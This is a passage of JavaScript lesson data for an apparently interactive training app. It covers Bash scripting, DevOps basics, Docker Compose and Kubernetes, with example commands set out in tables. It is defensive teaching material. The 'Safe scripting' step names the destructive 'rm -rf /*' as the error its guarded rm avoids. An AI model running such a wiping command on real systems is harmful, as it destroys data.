  draw:drawBSH,metrics:BSHMetrics,
  steps:[{"label": "First script", "tag": "BASICS", "title": "Your first Bash script", "text": "A script is a text file of commands. The first line, the shebang, says which program runs it. Make it executable with chmod, then run it with ./ in front of the name. Scripts turn repeated work into one safe command.", "idea": "Shebang, chmod +x, run. Start small and test often.", "scene": {"k": 0}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Shebang", "First line choosing the interpreter.", "#!/usr/bin/env bash", "Makes the script portable."], ["Create the file", "Write with an editor.", "nano hello.sh", "Keep scripts in ~/bin or a project folder."], ["Make executable", "Add execute permission.", "chmod +x hello.sh", "Without it you get Permission denied."], ["Run", "Use a path so the shell finds it.", "./hello.sh", "Plain hello.sh searches PATH, not the current folder."], ["Output", "Print text.", "echo \"Hello $USER\"", "Use double quotes to expand variables."], ["Exit status", "0 means success, anything else is failure.", "ls /nope; echo $?", "Scripts and automation depend on it."], ["Comments", "Lines starting with #.", "# check disk space", "Explain why, not only what."]]}, {"label": "Variables", "tag": "DATA", "title": "Variables, quoting and arguments", "text": "Assign with no spaces around the equals sign and read with a dollar sign. Always put variables in double quotes so spaces and special characters do not break the command. Arguments arrive as $1, $2 and so on.", "idea": "Quote every variable: \"$var\". Unquoted variables cause most beginner bugs.", "scene": {"k": 1}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Assign and use", "No spaces around =.", "host=\"web01\"; echo \"$host\"", "host = \"web01\" fails."], ["Quoting", "Double quotes expand variables, single quotes do not.", "echo \"$HOME\"   echo '$HOME'", "Prevents word splitting and globbing."], ["Arguments", "Values passed on the command line.", "./check.sh 10.0.0.5 22 uses $1 and $2", "$# is the count, \"$@\" is all of them."], ["Command substitution", "Store the output of a command.", "today=$(date +%F)", "Use $( ) not backticks."], ["Defaults", "Use a value if unset.", "port=\"${1:-22}\"", "Makes arguments optional."], ["Read input", "Ask the user.", "read -r -p \"Name: \" name   read -r -s -p \"Token: \" t", "-s hides typing, good for secrets. Never put secrets on the command line."], ["Environment", "Variables passed to programs.", "export EDITOR=nano   env | sort", "Scripts inherit exported variables."]]}, {"label": "Conditions", "tag": "LOGIC", "title": "if, tests and exit codes", "text": "Use if with [[ ]] for tests on strings, numbers and files. The condition is really a command, so exit status decides. Combine tests with && and ||.", "idea": "Test early, fail clearly: if something is missing, print why and exit non-zero.", "scene": {"k": 2}, "cols": ["Means", "Example", "Why it matters"], "rows": [["if/else", "Branch on a test.", "if [[ -f /etc/passwd ]]; then echo yes; else echo no; fi", "Always close with fi."], ["File tests", "Check files.", "[[ -f file ]] exists, -d directory, -r readable, -x executable, -s not empty", "Check before you read or delete."], ["String tests", "Compare text.", "[[ \"$user\" == \"root\" ]]   [[ -z \"$var\" ]] empty", "Spaces inside brackets are required."], ["Number tests", "Compare numbers.", "[[ \"$n\" -gt 10 ]]   (( n > 10 ))", "Use -eq -ne -lt -gt -le -ge."], ["And, or", "Combine tests or commands.", "[[ -f a && -r a ]]   mkdir d && cd d", "&& runs the next only if the first succeeded."], ["case", "Match many patterns.", "case \"$1\" in start) ... ;; stop) ... ;; *) echo usage ;; esac", "Cleaner than long if chains."], ["Exit on error", "Stop with a code and message.", "echo \"missing file\" >&2; exit 1", "Send errors to stderr (>&2)."]]}, {"label": "Loops", "tag": "REPEAT", "title": "for, while and reading files", "text": "Loops repeat work over lists, files or lines. A for loop goes through items, a while read loop goes through lines of a file safely. Avoid parsing ls output; use globs instead.", "idea": "for for lists and globs, while read for lines. Quote the variable inside.", "scene": {"k": 3}, "cols": ["Means", "Example", "Why it matters"], "rows": [["for list", "Repeat for each item.", "for h in web01 web02; do ping -c1 \"$h\"; done", "Good for hosts and users."], ["for glob", "Loop over files.", "for f in /var/log/*.log; do wc -l \"$f\"; done", "Safer than parsing ls."], ["Counting", "Number ranges.", "for i in $(seq 1 5); do echo \"$i\"; done", "Or for ((i=1;i<=5;i++))."], ["while read", "Process each line of a file.", "while read -r ip; do echo \"$ip\"; done < ips.txt", "-r keeps backslashes as they are."], ["Pipe into a loop", "Process command output.", "ss -tan | while read -r line; do ...; done", "Variables set inside a pipe loop are lost."], ["break and continue", "Stop or skip.", "[[ -z \"$x\" ]] && continue", "Keeps loops simple."], ["Parallel idea", "Run many in background.", "for h in ...; do ping -c1 \"$h\" & done; wait", "wait pauses until all finish."]]}, {"label": "Functions and options", "tag": "STRUCTURE", "title": "Functions, getopts and usage messages", "text": "Functions group steps and make scripts readable. Use local for function variables. getopts handles flags like -h and -f file. Always print a usage message when arguments are wrong.", "idea": "Small functions, local variables, a usage() function, and clear exit codes.", "scene": {"k": 4}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Function", "Define then call.", "greet() { local n=\"$1\"; echo \"Hi $n\"; }; greet Athul", "Use local so names do not leak."], ["Return value", "return gives a status, echo gives text.", "x=$(greet Athul)", "Status is 0 to 255 only."], ["getopts", "Parse -f value and -v.", "while getopts \"f:vh\" o; do case $o in f) file=$OPTARG;; v) verbose=1;; h) usage; exit 0;; esac; done", "Gives scripts familiar options."], ["usage", "Explain how to run it.", "usage() { echo \"Usage: $0 -f file\" >&2; }", "Print to stderr and exit 1 on bad input."], ["Script layout", "Predictable structure.", "set options, functions, parse args, main", "Easier to read and test."], ["Sourcing", "Reuse code from another file.", "source ./lib.sh", "Keep shared helpers in one place."]]}, {"label": "Text processing", "tag": "ANALYSIS", "title": "grep, awk, sed, sort and uniq on logs", "text": "Most security scripts read logs and count things. Combine small tools with pipes: grep selects lines, awk picks fields, sort and uniq -c count, sed edits text. Learn this pattern and you can answer many questions in a minute.", "idea": "Select, extract, sort, count. Test each stage separately before chaining them.", "scene": {"k": 5}, "cols": ["Means", "Example", "Why it matters"], "rows": [["grep", "Select matching lines.", "grep \"Failed password\" auth.log   grep -v CRON   grep -i error", "-v inverts, -i ignores case, -c counts."], ["awk fields", "Print chosen columns.", "awk '{print $1, $9}' access.log", "Fields split on whitespace by default."], ["sort and uniq", "Count unique values.", "awk '{print $1}' access.log | sort | uniq -c | sort -nr | head", "uniq needs sorted input."], ["cut", "Cut by delimiter.", "cut -d: -f1 /etc/passwd", "Lists all user names."], ["sed", "Replace text.", "sed 's/old/new/g' file   sed -n '10,20p' file", "Test without -i first."], ["Failed logins by IP", "A real example.", "grep 'Failed password' /var/log/auth.log | awk '{print $(NF-3)}' | sort | uniq -c | sort -nr | head", "Check the field position for your log format."], ["Redirects", "Send output to files.", "cmd > out.txt   cmd >> out.txt   cmd 2> err.txt   cmd > all.txt 2>&1", "> overwrites, >> appends."]]}, {"label": "Safe scripting", "tag": "QUALITY", "title": "set -euo pipefail, trap and ShellCheck", "text": "Bash keeps running after errors by default. Strict mode stops at the first problem. Use trap to clean up temporary files, mktemp for safe temp files, and ShellCheck to find mistakes before you run the script. Never put secrets in a script or on a command line; read them from a protected file or a masked prompt.", "idea": "Fail fast, clean up, check with shellcheck, protect secrets.", "scene": {"k": 6}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Strict mode", "Stop on errors and unset variables.", "set -euo pipefail", "Put near the top of every script."], ["Trap", "Run cleanup on exit.", "tmp=$(mktemp); trap 'rm -f \"$tmp\"' EXIT", "Cleans up even when the script fails."], ["ShellCheck", "Finds quoting and logic mistakes.", "shellcheck myscript.sh   sudo apt install shellcheck", "Fix every warning you understand."], ["Dangerous commands", "Check variables before rm.", "rm -rf \"${dir:?}\"/*", "${var:?} stops if empty, avoiding rm -rf /*."], ["Secrets", "Never in the script or arguments.", "read -r -s -p \"Token: \" t   chmod 600 secrets.env", "Arguments show in ps and history."], ["Logging", "Timestamped messages.", "log() { echo \"$(date -Is) $*\" >&2; }", "Makes debugging easy."], ["Debugging", "Trace what runs.", "bash -x script.sh   set -x", "Shows each command after expansion."]]}, {"label": "Real scripts", "tag": "PROJECTS", "title": "Useful scripts for admins and analysts", "text": "Put the pieces together. Each example here is short: write it, run ShellCheck, test on sample data, then schedule it with cron or a systemd timer if it should run regularly.", "idea": "One job per script, clear output, safe defaults.", "scene": {"k": 7}, "cols": ["Goal", "Core commands", "Notes"], "rows": [["Disk alert", "Warn when a disk is over 80 percent.", "df -h --output=pcent,target | tail -n +2 | awk '{gsub(\"%\",\"\",$1); if($1>80) print $2, $1\"%\"}'", "Run hourly and mail or log the output."], ["Failed login report", "Top IPs from auth.log.", "grep 'Failed password' /var/log/auth.log | awk '{print $(NF-3)}' | sort | uniq -c | sort -nr | head", "Daily report for a SOC."], ["Listening ports snapshot", "Save and compare.", "ss -tuln > ports-$(date +%F).txt; diff ports-old.txt ports-new.txt", "A new listener is a change to explain."], ["Backup", "Dated archive.", "tar -czf backup-$(date +%F).tar.gz /etc/ssh /etc/nginx", "Store a copy off the host and test restores."], ["File integrity", "Hash important files.", "sha256sum /etc/passwd /etc/ssh/sshd_config > hashes.txt; sha256sum -c hashes.txt", "Detects changes between runs."], ["Bulk host check", "Ping a list.", "while read -r h; do ping -c1 -W1 \"$h\" >/dev/null && echo \"$h up\" || echo \"$h down\"; done < hosts.txt", "Simple health check."], ["Schedule", "Run regularly.", "crontab -e   0 7 * * * /home/athul/bin/report.sh >> /var/log/report.log 2>&1", "Use absolute paths in cron."]]}]
});

/* ---------- DevOps fundamentals lesson ---------- */
var DEVM=[[["Level", "Beginner"], ["Core idea", "shared ownership"], ["Goal", "fast and safe"], ["Loop", "continuous"]], [["Level", "Beginner"], ["Stages", "8"], ["Glue", "CI/CD pipeline"], ["Feedback", "monitoring"]], [["Level", "Beginner"], ["Rule", "build once"], ["Config", "env vars"], ["Risk", "drift"]], [["Level", "Intermediate"], ["Metrics", "4 keys"], ["Source", "DORA"], ["Use", "improve, not punish"]], [["Level", "Beginner"], ["Stages", "6"], ["Output", "portfolio"], ["Cert ideas", "AWS, CKA, Terraform"]]];
var DEVN=[[["Plan", "what to build", "file", "run"], ["Code", "write and review", "gear", "ok"], ["Build", "compile, package", "server", "ok"], ["Test", "check quality", "shield", "ok"], ["Release", "ship it", "cloud", "ok"], ["Operate", "run and watch", "clock", "ok"]], [["Plan", "Jira, issues", "file", "run"], ["Code", "Git", "gear", "ok"], ["Build", "Docker, Maven", "server", "ok"], ["Test", "unit, security", "shield", "ok"], ["Deploy", "Kubernetes, Terraform", "cloud", "ok"], ["Monitor", "Prometheus, Grafana", "clock", "ok"]], [["Local", "your laptop", "server", "run"], ["Dev", "shared testing", "gear", "ok"], ["Test / QA", "automated checks", "shield", "ok"], ["Staging", "production copy", "cloud", "ok"], ["Production", "real users", "lock", "ok"], ["Config", "per environment", "file", "ok"]], [["Deploy frequency", "how often", "clock", "run"], ["Lead time", "commit to prod", "clock", "ok"], ["Change failure rate", "bad releases", "shield", "bad"], ["Recovery time", "how fast fixed", "gear", "ok"], ["Small batches", "less risk", "file", "ok"], ["Automation", "repeatable", "server", "ok"]], [["1 Foundations", "Linux, Git, network", "gear", "run"], ["2 Build and ship", "Docker, CI/CD", "server", "ok"], ["3 Cloud and IaC", "AWS, Terraform", "cloud", "ok"], ["4 Orchestrate", "Kubernetes, Helm", "shield", "ok"], ["5 Operate", "monitoring, SRE", "clock", "ok"], ["6 Secure and scale", "DevSecOps, design", "lock", "ok"]]];
var DEVC=["Plan, build, ship, run, learn", "Eight stages in an endless loop", "Same artifact, different config", "Fast and stable together", "Six stages, one project each"];
function DEVMetrics(s){return DEVM[s.k].map(function(r){return [r[0],r[1],'ok']})}
function drawDEV(s){
  IOY=70;var o='',q=Qnew(),k=s.k,N=DEVN[k],xs=[0.4,4.9,9.4],n=N.length,ys=n<=3?[2.6]:[0.2,5.2];
  N.forEach(function(d,i){var r=n<=3?0:(i<3?0:1),c=i%3;o+=fnode(q,n<=3?xs[i]:xs[c],ys[r],d[0],d[3],d[2],d[1])});
  o+=chip(330,30,DEVC[k],null);
  return Qflush(q)+o;
}
LESSONS.push({
  id:'devops',icon:'gear',parts:[["server", {}, "Team", "Developers and operators together."], ["cloud", {}, "Pipeline", "Automation that moves change to production."], ["file", {"t": "doc"}, "Metric", "Numbers that show if you are improving."], ["shield", {}, "Culture", "Shared ownership and blameless learning."]],name:'DevOps fundamentals',
  blurb:"What DevOps is, the lifecycle, environments, DORA metrics and a learning roadmap from beginner to expert.",
  legend:[["c-req", "current topic"], ["c-res", "related"], ["c-bad", "risk"]],
  draw:drawDEV,metrics:DEVMetrics,
  steps:[{"label": "What is DevOps", "tag": "START", "title": "DevOps in plain words", "text": "DevOps is a way of working where the people who build software and the people who run it share responsibility, automate the repetitive work and ship small changes often. The aim is faster delivery with fewer failures. It is a culture first, supported by practices and tools.", "idea": "Tools do not make DevOps. Shared ownership, automation and fast feedback do.", "scene": {"k": 0}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Before DevOps", "Developers wrote code and threw it to operations, who ran it. Each side blamed the other.", "Release every 6 months, long outage windows", "Slow, risky releases and little learning."], ["DevOps culture", "Shared responsibility, blameless learning, small steps.", "You build it, you run it", "People care about the whole journey, not just their part."], ["Automation", "Machines do repeatable work.", "CI builds, tests, deploys, infrastructure as code", "Fewer mistakes and faster feedback."], ["Measurement", "Decide with data.", "Deploy frequency, failure rate, recovery time", "Shows if you are improving."], ["Sharing", "Knowledge and tools open across teams.", "Runbooks, shared dashboards, code review", "Removes single points of knowledge."], ["CALMS", "A checklist for DevOps health.", "Culture, Automation, Lean, Measurement, Sharing", "Use it to review a team."]]}, {"label": "Lifecycle", "tag": "LOOP", "title": "The DevOps lifecycle and the pipeline", "text": "Work moves around a loop: plan, code, build, test, release, deploy, operate, monitor, then back to plan with what you learned. Each stage has tools, and a CI/CD pipeline connects them so a change moves from a laptop to production with checks along the way.", "idea": "The loop never ends. Monitoring feeds the next plan.", "scene": {"k": 1}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Plan", "Decide what to do and why.", "Issues, tickets, boards", "Small, clear tasks ship faster."], ["Code", "Write and review changes.", "Git branches and pull requests", "Review catches mistakes early."], ["Build", "Turn code into something runnable.", "docker build, npm run build", "The same artifact moves to every environment."], ["Test", "Check it works and is safe.", "Unit tests, linting, security scans", "Cheapest place to find bugs."], ["Release and deploy", "Put it in front of users.", "Rolling, blue-green, canary", "Safe rollout limits damage."], ["Operate and monitor", "Keep it running and watch it.", "Logs, metrics, alerts", "Production tells you what is really happening."], ["Feedback", "Learn and change the plan.", "Post-incident review, user feedback", "Closes the loop."]]}, {"label": "Environments", "tag": "STAGES", "title": "Dev, test, staging and production", "text": "Code moves through environments that look more and more like production. Keeping them similar avoids the classic \"works on my machine\" problem. Configuration changes between environments, the code does not.", "idea": "Build once, deploy the same artifact everywhere, change only the configuration.", "scene": {"k": 2}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Local", "Your own machine.", "docker compose up", "Fast feedback while coding."], ["Development", "A shared environment for integration.", "Feature branches deployed automatically", "Finds integration issues early."], ["Staging", "A near-copy of production.", "Same versions, smaller size", "Final check before release."], ["Production", "The real system.", "Real users and real data", "Changes here need approvals and monitoring."], ["Environment drift", "Environments slowly become different.", "Manual hot-fixes on one server", "Use IaC to rebuild identically."], ["Configuration", "Separate settings from code.", "DATABASE_URL, API_KEY from env or a secret store", "Never hard-code secrets."]]}, {"label": "Metrics", "tag": "MEASURE", "title": "DORA metrics and how to improve", "text": "The DORA research identified four numbers that predict software delivery performance: how often you deploy, how long a change takes to reach production, how often changes fail and how fast you recover (called failed deployment recovery time since 2023). In 2024 DORA added a fifth metric, rework rate, the share of unplanned deployments caused by production incidents. Elite teams are both faster and more stable. Speed and safety are not a trade-off.", "idea": "Measure the four keys, find the bottleneck, improve one thing at a time.", "scene": {"k": 3}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Deployment frequency", "How often you release to production.", "Daily or on demand versus monthly", "More frequent releases are usually smaller and safer."], ["Lead time for changes", "Time from commit to running in production.", "Hours versus weeks", "Short lead time means fast feedback."], ["Change failure rate", "Share of releases that cause a problem.", "5 percent versus 30 percent", "Shows the quality of testing and review."], ["Failed deployment recovery time", "How quickly service recovers after a failure.", "Minutes versus days", "Depends on monitoring and rollback."], ["How to improve", "Remove delays and manual steps.", "Automate tests, smaller pull requests, feature flags", "Fix the biggest bottleneck first."], ["Misuse", "Metrics become targets and get gamed.", "Rewarding individuals on deploy count", "Use them to help teams, not rank people."]]}, {"label": "Roadmap", "tag": "PATH", "title": "Your path from beginner to expert", "text": "DevOps is wide, so learn in layers. First Linux, networking and Git. Then containers and CI/CD. Then cloud, infrastructure as code and orchestration. Then monitoring, security and reliability. Build a small project at every stage and keep it in a public repository.", "idea": "Depth beats lists of tools. One working project per stage is worth more than ten tutorials.", "scene": {"k": 4}, "cols": ["Stage", "Learn", "Prove it with"], "rows": [["Stage 1: Foundations", "Linux commands, networking, Git, a scripting language.", "Bash script, Git workflow on GitHub", "Everything else sits on these."], ["Stage 2: Build and ship", "Docker, Compose, CI with GitHub Actions.", "A containerised app with a pipeline", "Shows you can automate delivery."], ["Stage 3: Cloud and IaC", "A cloud provider, Terraform, Ansible.", "A VPC and server created by code", "Infrastructure as code is core."], ["Stage 4: Orchestrate", "Kubernetes, Helm, Ingress.", "App on a cluster with probes and autoscaling", "Most teams run containers on Kubernetes."], ["Stage 5: Operate", "Monitoring, logging, SLOs, incidents.", "Dashboards and alerts for your app", "Running software is half the job."], ["Stage 6: Secure and scale", "Secrets, scanning, architecture, cost.", "Pipeline with scans, documented design", "Separates senior from junior."], ["Habits", "Read docs, write notes, break things safely.", "A lab, a blog or notes repository", "Learning in public builds a track record."]]}]
});

/* ---------- Docker images and Compose lesson ---------- */
var COMM=[[["Level", "Beginner"], ["File", "Dockerfile"], ["Cache", "layer cache"], ["Goal", "small, safe"]], [["Level", "Intermediate"], ["Keyword", "FROM ... AS"], ["Tag", "commit or semver"], ["Scan", "trivy"]], [["Level", "Intermediate"], ["File", "compose.yaml"], ["Start", "docker compose up -d"], ["Stop", "docker compose down"]], [["Level", "Intermediate"], ["Debug", "logs, inspect, exec"], ["Clean", "docker system prune"], ["Limits", "--memory --cpus"]]];
var COMN=[[["FROM", "base image", "disk", "run"], ["COPY deps", "package files", "file", "ok"], ["RUN install", "dependencies", "gear", "ok"], ["COPY src", "your code", "file", "ok"], ["USER", "non-root", "lock", "ok"], ["CMD", "start command", "server", "ok"]], [["builder", "compile", "gear", "run"], ["COPY --from", "take output", "file", "ok"], ["final image", "small", "disk", "ok"], ["tag v1.2.0", "version", "key", "ok"], ["push", "registry", "cloud", "ok"], ["scan", "vulnerabilities", "shield", "ok"]], [["web", "your app", "server", "run"], ["db", "postgres", "disk", "ok"], ["cache", "redis", "gear", "ok"], ["network", "service names", "cloud", "ok"], ["volume", "keeps data", "disk", "ok"], [".env", "settings", "file", "ok"]], [["volume", "managed storage", "disk", "run"], ["bind mount", "host folder", "file", "ok"], ["bridge network", "private LAN", "cloud", "ok"], ["logs", "docker logs", "file", "ok"], ["exec", "shell inside", "gear", "ok"], ["inspect", "details", "key", "ok"]]];
var COMC=["Rarely-changing layers first", "Build big, ship small", "docker compose up starts it all", "Logs, inspect, exec"];
function COMMetrics(s){return COMM[s.k].map(function(r){return [r[0],r[1],'ok']})}
function drawCOM(s){
  IOY=70;var o='',q=Qnew(),k=s.k,N=COMN[k],xs=[0.4,4.9,9.4],n=N.length,ys=n<=3?[2.6]:[0.2,5.2];
  N.forEach(function(d,i){var r=n<=3?0:(i<3?0:1),c=i%3;o+=fnode(q,n<=3?xs[i]:xs[c],ys[r],d[0],d[3],d[2],d[1])});
  o+=chip(330,30,COMC[k],null);
  return Qflush(q)+o;
}
LESSONS.push({
  id:'compose',icon:'server',parts:[["server", {}, "Container", "A running instance of an image."], ["cloud", {}, "Registry", "Where images are stored."], ["file", {"t": "doc"}, "Compose file", "Describes all services in YAML."], ["shield", {}, "Scan", "Finds known vulnerabilities in images."]],name:'Docker images and Compose',
  blurb:"Write efficient Dockerfiles, use multi-stage builds and tags, run multi-container apps with Compose and troubleshoot containers.",
  legend:[["c-req", "current topic"], ["c-res", "related"], ["c-bad", "risk"]],
  draw:drawCOM,metrics:COMMetrics,
  steps:[{"label": "Images", "tag": "BUILD", "title": "Writing a good Dockerfile", "text": "A Dockerfile is a recipe of layers. Each instruction adds a layer and Docker caches unchanged layers, so order matters: put things that rarely change first. Small images start faster and have less to attack.", "idea": "Order from least to most changing, copy only what you need and run as a non-root user.", "scene": {"k": 0}, "cols": ["Means", "Example", "Why it matters"], "rows": [["FROM", "Pick the base image.", "FROM node:24-alpine", "Small official bases reduce size and risk."], ["WORKDIR and COPY", "Set a folder and copy files in.", "WORKDIR /app   COPY package*.json ./", "Copy dependency files before code to reuse the cache."], ["RUN", "Run a command at build time.", "RUN npm ci --omit=dev", "Combine related commands to keep layers few."], ["CMD and ENTRYPOINT", "What runs when the container starts.", "CMD [\"node\",\"server.js\"]", "Use the exec form with brackets."], ["EXPOSE and ENV", "Document the port and set defaults.", "EXPOSE 3000   ENV NODE_ENV=production", "EXPOSE is documentation, publishing happens at run time."], [".dockerignore", "Keep junk out of the build.", "node_modules, .git, .env", "Faster builds and no leaked secrets."], ["Non-root user", "Do not run as root.", "USER node", "Limits damage if the app is compromised."]]}, {"label": "Multi-stage", "tag": "OPTIMISE", "title": "Multi-stage builds and tags", "text": "A multi-stage build compiles in one stage and copies only the result into a small final image, leaving compilers and source behind. Tag images with a version or a commit hash so you can always tell what is running. Avoid relying on the latest tag.", "idea": "Build big, ship small. Pin versions and tag by commit.", "scene": {"k": 1}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Multi-stage", "Several FROM lines, last one is shipped.", "FROM golang:1.26 AS build ... FROM alpine COPY --from=build /app/app /app", "Image shrinks from hundreds of MB to a few."], ["Tags", "Names for image versions.", "docker build -t myapp:1.4.2 .   docker tag myapp:1.4.2 registry/myapp:1.4.2", "Traceable deployments."], ["Avoid latest", "latest moves without notice.", "Pin myapp:1.4.2 or a digest", "Same tag, different image causes surprises."], ["Digest", "The exact content hash.", "myapp@sha256:3f1a...", "Immutable reference."], ["Registry", "Where images are stored.", "Docker Hub, GitHub Container Registry, AWS ECR", "Pipelines push, clusters pull."], ["Scan", "Find known vulnerabilities.", "trivy image myapp:1.4.2", "Fail the build on critical findings."], ["Layer inspection", "See what makes the size.", "docker history myapp:1.4.2", "Find big layers to trim."]]}, {"label": "Compose", "tag": "MULTI", "title": "Docker Compose for multi-container apps", "text": "Real apps use several containers: a web service, a database, a cache. Compose describes them in one YAML file and starts everything with one command. Services reach each other by name on a private network that Compose creates.", "idea": "One file, one command: docker compose up. Services talk by name.", "scene": {"k": 2}, "cols": ["Means", "Example", "Why it matters"], "rows": [["services", "Each container in the app.", "services: web: build: . ports: [\"8080:3000\"]", "The core of the file."], ["Networking", "Services reach each other by name.", "DATABASE_HOST=db", "No IP addresses needed."], ["volumes", "Keep data when containers are recreated.", "volumes: - pgdata:/var/lib/postgresql/data", "Databases need persistent storage."], ["depends_on and healthcheck", "Start order and readiness.", "depends_on: db: condition: service_healthy", "Prevents the app starting before the database."], ["environment and .env", "Pass settings.", "environment: - POSTGRES_PASSWORD=${DB_PASS}", "Keep secrets out of the file, use an .env file or secrets."], ["Commands", "Run and inspect.", "docker compose up -d   docker compose ps   docker compose logs -f web   docker compose down", "Learn these five."], ["Limits", "Compose is for one host.", "Local development, small deployments", "Move to Kubernetes for many hosts."]]}, {"label": "Storage and network", "tag": "RUNTIME", "title": "Volumes, networks and troubleshooting", "text": "Containers are disposable, so anything that must survive goes in a volume. Containers on the same user-defined network find each other by name. When something breaks, read the logs, inspect the container and get a shell inside it.", "idea": "Logs first, then inspect, then exec into the container.", "scene": {"k": 3}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Volumes and bind mounts", "Volumes are managed by Docker, bind mounts map a host folder.", "docker volume create data   -v data:/var/lib/app   -v $(pwd):/app", "Volumes for data, bind mounts for local development."], ["Networks", "Isolate and connect containers.", "docker network create appnet   docker run --network appnet ...", "Only containers on the network can reach each other."], ["Logs", "Container output.", "docker logs -f --tail 100 web", "First place to look."], ["Exec", "Run a command inside.", "docker exec -it web sh", "Test connectivity and read files."], ["Inspect", "Full details in JSON.", "docker inspect web   docker stats", "Check ports, mounts, IP and resource use."], ["Resource limits", "Stop one container eating the host.", "docker run --memory 512m --cpus 1 myapp", "Prevents noisy neighbours."], ["Cleanup", "Remove unused objects.", "docker system prune -a --volumes (careful)", "Volumes may hold data. Read the prompt."]]}]
});

/* ---------- Kubernetes in practice lesson ---------- */
var K8SM=[[["Level", "Intermediate"], ["CLI", "kubectl"], ["Config", "YAML"], ["Link", "labels"]], [["Level", "Intermediate"], ["Plain", "ConfigMap"], ["Sensitive", "Secret"], ["Storage", "PVC"]], [["Level", "Advanced"], ["Probe", "HTTP /healthz"], ["HPA", "CPU target 70"], ["Limit", "OOMKilled"]], [["Level", "Advanced"], ["Package", "Helm"], ["Debug", "describe logs exec"], ["Errors", "CrashLoopBackOff"]]];
var K8SN=[[["Deployment", "desired state", "gear", "run"], ["ReplicaSet", "keeps N pods", "server", "ok"], ["Pod", "your containers", "disk", "ok"], ["Service", "stable address", "cloud", "ok"], ["Ingress", "HTTP routing", "shield", "ok"], ["Namespace", "a folder", "file", "ok"]], [["ConfigMap", "settings", "file", "run"], ["Secret", "sensitive values", "lock", "ok"], ["env / volume", "how pods read", "gear", "ok"], ["PVC", "storage request", "disk", "ok"], ["StorageClass", "how to provision", "disk", "ok"], ["RBAC", "who can read", "key", "ok"]], [["liveness", "is it stuck", "clock", "run"], ["readiness", "can it serve", "shield", "ok"], ["requests", "reserve", "server", "ok"], ["limits", "cap use", "lock", "ok"], ["HPA", "scale pods", "gear", "ok"], ["PDB", "keep minimum up", "key", "ok"]], [["chart", "package", "file", "run"], ["values.yaml", "settings", "gear", "ok"], ["helm install", "release", "cloud", "ok"], ["describe", "events", "key", "ok"], ["logs", "app output", "file", "ok"], ["exec", "shell", "server", "ok"]]];
var K8SC=["Deployment, Service, Ingress", "Config out of the image", "Probes, requests, autoscaling", "describe, logs, exec"];
function K8SMetrics(s){return K8SM[s.k].map(function(r){return [r[0],r[1],'ok']})}
function drawK8S(s){
  IOY=70;var o='',q=Qnew(),k=s.k,N=K8SN[k],xs=[0.4,4.9,9.4],n=N.length,ys=n<=3?[2.6]:[0.2,5.2];
  N.forEach(function(d,i){var r=n<=3?0:(i<3?0:1),c=i%3;o+=fnode(q,n<=3?xs[i]:xs[c],ys[r],d[0],d[3],d[2],d[1])});
  o+=chip(330,30,K8SC[k],null);
  return Qflush(q)+o;
}
LESSONS.push({
  id:'k8sprod',icon:'shield',parts:[["server", {}, "Cluster", "Nodes that run your pods."], ["cloud", {}, "Service", "Stable address for changing pods."], ["file", {"t": "doc"}, "Manifest", "YAML that declares the desired state."], ["shield", {}, "RBAC", "Who may do what in the cluster."]],name:'Kubernetes in practice',
  blurb:"Deployments, Services, Ingress, ConfigMaps, Secrets, probes, autoscaling, Helm and the debugging routine for real clusters.",
  legend:[["c-req", "current topic"], ["c-res", "related"], ["c-bad", "risk"]],
  draw:drawK8S,metrics:K8SMetrics,
  steps:[{"label": "Objects", "tag": "RESOURCES", "title": "Pods, Deployments and Services", "text": "You rarely create pods directly. A Deployment describes the desired state (image, replicas) and keeps it true. A Service gives those pods one stable address, and Ingress routes outside traffic to Services by host or path. Everything is defined in YAML and applied with kubectl.", "idea": "Declare what you want, Kubernetes makes it so. Labels connect Services to pods.", "scene": {"k": 0}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Pod", "The smallest unit: one or more containers sharing network and storage.", "kubectl get pods", "Pods are disposable and get new IPs."], ["Deployment", "Manages pods and rolling updates.", "kubectl create deployment web --image=nginx --replicas=3", "Self-healing and rollouts."], ["Service", "A stable name and IP in front of pods.", "ClusterIP, NodePort, LoadBalancer", "Pods come and go, Services stay."], ["Ingress", "Routes outside HTTP traffic to Services.", "host: app.example.com path: /api", "One entry point with TLS. The ingress-nginx controller was retired in March 2026, so new setups use Gateway API or another controller."], ["Namespace", "Separate teams or environments in one cluster.", "kubectl create namespace staging", "Quotas and access can be set per namespace."], ["Labels and selectors", "Key-value tags used to find objects.", "app=web", "A Service selects pods by label."], ["YAML manifests", "Declarative definitions.", "kubectl apply -f deploy.yaml", "Store them in Git."]]}, {"label": "Config and secrets", "tag": "SETTINGS", "title": "ConfigMaps, Secrets and storage", "text": "Keep configuration outside the image. ConfigMaps hold plain settings, Secrets hold sensitive values (base64 encoded, not encrypted by default, so restrict access and enable encryption at rest). Persistent storage uses PersistentVolumeClaims.", "idea": "Same image everywhere, different ConfigMap and Secret per environment.", "scene": {"k": 1}, "cols": ["Means", "Example", "Why it matters"], "rows": [["ConfigMap", "Non-secret settings.", "kubectl create configmap app-config --from-literal=LOG_LEVEL=info", "Change settings without rebuilding."], ["Secret", "Passwords, tokens, keys.", "kubectl create secret generic db --from-literal=password=... (use a file or prompt, not shell history)", "Base64 is not encryption. Limit access."], ["Use in a pod", "Inject as env vars or mounted files.", "envFrom: configMapRef / volumeMounts", "Mounted files can update without restart."], ["PersistentVolumeClaim", "A request for storage.", "storage: 10Gi accessModes: ReadWriteOnce", "Databases and uploads need it."], ["StatefulSet", "Pods with stable names and storage.", "postgres-0, postgres-1", "For databases and queues."], ["External secrets", "Pull from a vault.", "External Secrets Operator, Vault, cloud secret manager", "Better than secrets in Git."], ["RBAC", "Roles bind users to permissions.", "Role, RoleBinding, ServiceAccount", "Least privilege inside the cluster."]]}, {"label": "Health and scale", "tag": "RELIABILITY", "title": "Probes, resources and autoscaling", "text": "Kubernetes needs to know when your app is alive and ready. Liveness probes restart a stuck container, readiness probes keep traffic away until it can serve. Requests and limits tell the scheduler how much CPU and memory to reserve. The Horizontal Pod Autoscaler adds pods when load rises.", "idea": "Always set probes and resource requests. Without them the cluster is guessing.", "scene": {"k": 2}, 